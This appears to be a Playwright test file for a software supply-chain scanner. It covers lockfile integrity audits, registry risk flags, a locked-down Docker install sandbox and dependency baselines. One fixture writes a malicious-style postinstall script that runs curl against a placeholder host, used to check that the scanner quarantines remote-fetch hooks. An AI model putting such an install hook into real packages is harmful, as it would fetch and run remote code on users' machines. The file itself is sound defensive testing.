const { test, expect } = require("@playwright/test");
const crypto = require("node:crypto");
const fs = require("fs");
const os = require("os");
const path = require("path");
const zlib = require("node:zlib");
const { analyzeProject, isIntegrityValid } = require("../src/engine/dependency_analyzer.js");
const { checkRegistryMetadata } = require("../src/engine/maintainer_risk.js");
const {
  buildDockerArgs,
  findProjectLock,
  inspectInstalledLifecycleHooks,
  parseMonitorEvents
} = require("../src/engine/install_sandbox.js");
const {
  compareDependencyGraphs,
  runSupplyChainPipeline
} = require("../src/engine/supply_chain_pipeline.js");
const { scanProject, scanTarball } = require("../src/engine/pre_exec_screener.js");

const VALID_INTEGRITY = `sha512-${crypto.createHash("sha512").update("prooflock-fixture-integrity").digest("base64")}`;

function createTempDirectory() {
  return fs.mkdtempSync(path.join(os.tmpdir(), "prooflock-supply-chain-test-"));
}

function writeNpmFixture(directory, options = {}) {
  const manifest = {
    name: "prooflock-fixture",
    version: "1.0.0",
    dependencies: { "fixture-package": "^1.2.0" }
  };
  fs.writeFileSync(path.join(directory, "package.json"), JSON.stringify(manifest, null, 2));
  fs.writeFileSync(path.join(directory, "package-lock.json"), JSON.stringify({
    name: manifest.name,
    version: manifest.version,
    lockfileVersion: 3,
    packages: {
      "": { name: manifest.name, version: manifest.version, dependencies: manifest.dependencies },
      "node_modules/fixture-package": {
        version: options.version || "1.2.3",
        resolved: "https://registry.npmjs.org/fixture-package/-/fixture-package-1.2.3.tgz",
        integrity: options.integrity || VALID_INTEGRITY
      },
      "node_modules/transitive-fixture": {
        version: "2.3.4",
        resolved: "https://registry.npmjs.org/transitive-fixture/-/transitive-fixture-2.3.4.tgz",
        integrity: VALID_INTEGRITY
      }
    }
  }, null, 2));
}

test("pre-exec screener flags undocumented native builds and persistence targets", () => {
  const directory = createTempDirectory();
  try {
    fs.writeFileSync(path.join(directory, "package.json"), JSON.stringify({
      name: "suspicious-fixture",
      scripts: { postinstall: "node-gyp rebuild && echo installed" }
    }));
    fs.writeFileSync(path.join(directory, "binding.gyp"), "{}");
    fs.mkdirSync(path.join(directory, ".github", "workflows"), { recursive: true });
    fs.writeFileSync(path.join(directory, ".github", "workflows", "persistence.yml"), "name: fixture");

    const report = scanProject(directory);
    expect(report.status).toBe("QUARANTINE");
    expect(report.findings.map((finding) => finding.code)).toContain("persistence-path-target");
    expect(report.findings.map((finding) => finding.code)).not.toContain("native-build-file-undocumented");

    fs.writeFileSync(path.join(directory, "package.json"), JSON.stringify({
      name: "suspicious-fixture",
      scripts: {}
    }));
    const undocumented = scanProject(directory);
    expect(undocumented.findings.map((finding) => finding.code)).toContain("native-build-file-undocumented");

    const header = Buffer.alloc(512);
    Buffer.from("package/binding.gyp").copy(header, 0);
    Buffer.from("00000000000", "ascii").copy(header, 124);
    const size = Buffer.alloc(1024);
    header.copy(size, 0);
    const tarball = path.join(directory, "fixture.tgz");
    fs.writeFileSync(tarball, zlib.gzipSync(size));
    expect(scanTarball(tarball).findings.map((finding) => finding.code))
      .toContain("native-build-file-in-tarball");
  } finally {
    fs.rmSync(directory, { recursive: true, force: true });
  }
});

test("audits npm and pnpm locks for manifest consistency and integrity", () => {
  expect(isIntegrityValid(VALID_INTEGRITY)).toBe(true);
  expect(isIntegrityValid("sha512-YQ==")).toBe(false);
  const npmDirectory = createTempDirectory();
  const pnpmDirectory = createTempDirectory();
  try {
    writeNpmFixture(npmDirectory);
    const npmReport = analyzeProject(npmDirectory);
    expect(npmReport.lockfiles[0].type).toBe("npm");
    expect(npmReport.directDependencies[0].lockedVersion).toBe("1.2.3");
    expect(npmReport.registryPackages).toContain("transitive-fixture");
    expect(npmReport.findings).toEqual([]);

    fs.writeFileSync(path.join(npmDirectory, "package-lock.json"), JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": { dependencies: { "fixture-package": "^2.0.0" } },
        "node_modules/fixture-package": {
          version: "1.2.3",
          resolved: "https://registry.npmjs.org/fixture-package/-/fixture-package-1.2.3.tgz",
          integrity: "invalid"
        }
      }
    }));
    const invalidReport = analyzeProject(npmDirectory);
    expect(invalidReport.findings.map((finding) => finding.code)).toContain("missing-or-invalid-integrity");
    expect(invalidReport.findings.map((finding) => finding.code)).toContain("manifest-lock-specifier-mismatch");

    fs.writeFileSync(path.join(pnpmDirectory, "package.json"), JSON.stringify({
      name: "prooflock-fixture",
      dependencies: { "fixture-package": "^1.2.0" }
    }));
    fs.writeFileSync(path.join(pnpmDirectory, "pnpm-lock.yaml"), `lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      fixture-package:
        specifier: ^1.2.0
        version: 1.2.3
packages:
  /fixture-package@1.2.3:
    resolution:
      integrity: ${VALID_INTEGRITY}
`);
    const pnpmReport = analyzeProject(pnpmDirectory);
    expect(pnpmReport.lockfiles[0].type).toBe("pnpm");
    expect(pnpmReport.directDependencies[0].lockedVersion).toBe("1.2.3");
    expect(pnpmReport.registryPackages).toContain("fixture-package");
    expect(pnpmReport.findings).toEqual([]);
  } finally {
    fs.rmSync(npmDirectory, { recursive: true, force: true });
    fs.rmSync(pnpmDirectory, { recursive: true, force: true });
  }
});

test("flags npm packages with rapid release spikes", async () => {
  const now = Date.parse("2026-11-27T00:00:00Z");
  const time = { created: new Date(now - 365 * 86400000).toISOString() };
  for (let index = 0; index < 24; index += 1) {
    time[`1.0.${index}`] = new Date(now - index * 6 * 3600000).toISOString();
  }
  for (let index = 0; index < 3; index += 1) {
    time[`2.0.${index}`] = new Date(now - (10 + index * 5) * 86400000).toISOString();
  }
  const response = {
    ok: true,
    status: 200,
    json: async () => ({
      time,
      versions: {},
      maintainers: [{ name: "single-maintainer" }]
    })
  };

  const report = await checkRegistryMetadata("fixture-package", {
    fetchImpl: async () => response,
    now
  });
  expect(report.status).toBe("AUDITED");
  expect(report.rapidReleaseSpike).toBe(true);
  expect(report.flags).toContain("Rapid release spike detected");
  expect(report.flags).toContain("Single maintainer dependency risk");
  expect(report.risk).toBe("HIGH");
});

test("retries transient npm registry failures", async () => {
  let attempts = 0;
  const now = Date.parse("2026-11-27T00:00:00Z");
  const report = await checkRegistryMetadata("fixture-package", {
    now,
    retries: 2,
    timeoutMs: 100,
    fetchImpl: async () => {
      attempts += 1;
      if (attempts === 1) throw new Error("temporary registry timeout");
      return {
        ok: true,
        status: 200,
        json: async () => ({
          time: { created: new Date(now - 365 * 86400000).toISOString() },
          maintainers: [{ name: "maintainer-one" }, { name: "maintainer-two" }]
        })
      };
    }
  });

  expect(attempts).toBe(2);
  expect(report.status).toBe("AUDITED");
  expect(report.risk).toBe("LOW");
});

test("selects the declared install manager and enforces isolated lifecycle arguments", () => {
  const directory = createTempDirectory();
  try {
    fs.writeFileSync(path.join(directory, "package.json"), JSON.stringify({
      packageManager: "pnpm@9.15.9"
    }));
    fs.writeFileSync(path.join(directory, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n");
    fs.writeFileSync(path.join(directory, "package-lock.json"), "{}");
    expect(findProjectLock(directory, { packageManager: "pnpm@9.15.9" }).type).toBe("pnpm");

    const args = buildDockerArgs(directory, "C:\\monitor.cjs", "pnpm", "lifecycle");
    const uid = typeof process.getuid === "function" ? process.getuid() : 1000;
    const gid = typeof process.getgid === "function" ? process.getgid() : 1000;
    expect(args).toContain("none");
    expect(args).toContain("--cap-drop");
    expect(args).toContain("ALL");
    expect(args).toContain("no-new-privileges");
    expect(args).toContain("--read-only");
    expect(args).toContain("--offline");
    expect(args).not.toContain("--privileged");
    expect(args[args.indexOf("--user") + 1]).toBe(`${uid}:${gid}`);

    const events = parseMonitorEvents(
      `PROOFLOCK_INSTALL_EVENT:${JSON.stringify({ type: "process-spawn-attempt", command: "node" })}\n`
    );
    expect(events).toHaveLength(1);
    expect(events[0].type).toBe("process-spawn-attempt");
  } finally {
    fs.rmSync(directory, { recursive: true, force: true });
  }
});

test("quarantines suspicious dependency lifecycle hooks before execution", () => {
  const workspace = createTempDirectory();
  try {
    const packageDirectory = path.join(workspace, "node_modules", "fixture-package");
    fs.mkdirSync(path.join(packageDirectory, "scripts"), { recursive: true });
    fs.writeFileSync(path.join(packageDirectory, "package.json"), JSON.stringify({
      name: "fixture-package",
      version: "1.0.0",
      scripts: { postinstall: "node scripts/postinstall.js" }
    }));
    fs.writeFileSync(
      path.join(packageDirectory, "scripts", "postinstall.js"),
      'require("child_process").exec("curl https://example.invalid/install");'
    );

    const inspection = inspectInstalledLifecycleHooks(workspace);
    expect(inspection.status).toBe("QUARANTINED");
    expect(inspection.findings[0].package).toBe("fixture-package");
    expect(inspection.findings[0].signals).toContain("remote-fetch");
    expect(inspection.findings[0]).not.toHaveProperty("command");
  } finally {
    fs.rmSync(workspace, { recursive: true, force: true });
  }
});

test("compares dependency graph identities and versions against a baseline", () => {
  const diff = compareDependencyGraphs(
    [
      { name: "existing", version: "2.0.0", packagePath: "node_modules/existing" },
      { name: "new", version: "1.0.0", packagePath: "node_modules/new" }
    ],
    [{ name: "existing", version: "1.0.0", packagePath: "node_modules/existing" }]
  );

  expect(diff.status).toBe("CHANGED");
  expect(diff.added.map((item) => item.name)).toEqual(["new"]);
  expect(diff.changed[0].previous.version).toBe("1.0.0");
  expect(diff.changed[0].current.version).toBe("2.0.0");
});

test("writes all four structured evidence stages from an orchestrated run", async () => {
  const projectDirectory = createTempDirectory();
  const artifactDir = createTempDirectory();
  try {
    writeNpmFixture(projectDirectory);
    const result = await runSupplyChainPipeline({
      runId: "test-supply-chain-run",
      projectDirectory,
      artifactDir,
      registryCheck: async (name) => ({
        package: name,
        status: "AUDITED",
        risk: "LOW",
        flags: []
      }),
      sandboxRun: async () => ({ status: "COMPLETED" })
    });

    expect(result.finalReport.status).toBe("COMPLETED");
    expect(result.stage2.checkedPackages).toBe(2);
    expect(result.stage2.results.map((item) => item.package)).toContain("transitive-fixture");
    for (const artifactName of [
      "stage1_telemetry.json",
      "stage2_telemetry.json",
      "stage3_telemetry.json",
      "stage4_telemetry.json",
      "final_report.json"
    ]) {
      const artifact = JSON.parse(fs.readFileSync(path.join(artifactDir, artifactName), "utf8"));
      expect(artifact.runId).toBe("test-supply-chain-run");
    }
  } finally {
    fs.rmSync(projectDirectory, { recursive: true, force: true });
    fs.rmSync(artifactDir, { recursive: true, force: true });
  }
});

test("blocks new dependencies when a configured baseline has not approved them", async () => {
  const projectDirectory = createTempDirectory();
  const artifactDir = createTempDirectory();
  try {
    writeNpmFixture(projectDirectory);
    const result = await runSupplyChainPipeline({
      runId: "test-new-dependency-block",
      projectDirectory,
      artifactDir,
      baselineDependencyGraph: [],
      registryCheck: async (name) => ({
        package: name,
        status: "AUDITED",
        risk: "LOW",
        flags: []
      }),
      sandboxRun: async () => ({ status: "COMPLETED" })
    });

    expect(result.stage1.dependencyDiff.added.length).toBeGreaterThan(0);
    expect(result.finalReport.status).toBe("BLOCKED");
    expect(result.stage4.summary.addedDependencies).toBe(result.stage1.dependencyDiff.added.length);
  } finally {
    fs.rmSync(projectDirectory, { recursive: true, force: true });
    fs.rmSync(artifactDir, { recursive: true, force: true });
  }
});

test("blocks changed dependency versions against a configured baseline by default", async () => {
  const projectDirectory = createTempDirectory();
  const artifactDir = createTempDirectory();
  try {
    writeNpmFixture(projectDirectory);
    const graph = analyzeProject(projectDirectory).dependencyGraph;
    const baseline = graph.map((item, index) => ({
      ...item,
      version: index === 0 ? "0.0.1" : item.version
    }));
    const result = await runSupplyChainPipeline({
      runId: "test-version-change-block",
      projectDirectory,
      artifactDir,
      baselineDependencyGraph: baseline,
      registryCheck: async (name) => ({
        package: name,
        status: "AUDITED",
        risk: "LOW",
        flags: []
      }),
      sandboxRun: async () => ({ status: "COMPLETED" })
    });

    expect(result.stage1.dependencyDiff.changed).toHaveLength(1);
    expect(result.finalReport.status).toBe("BLOCKED");
  } finally {
    fs.rmSync(projectDirectory, { recursive: true, force: true });
    fs.rmSync(artifactDir, { recursive: true, force: true });
  }
});
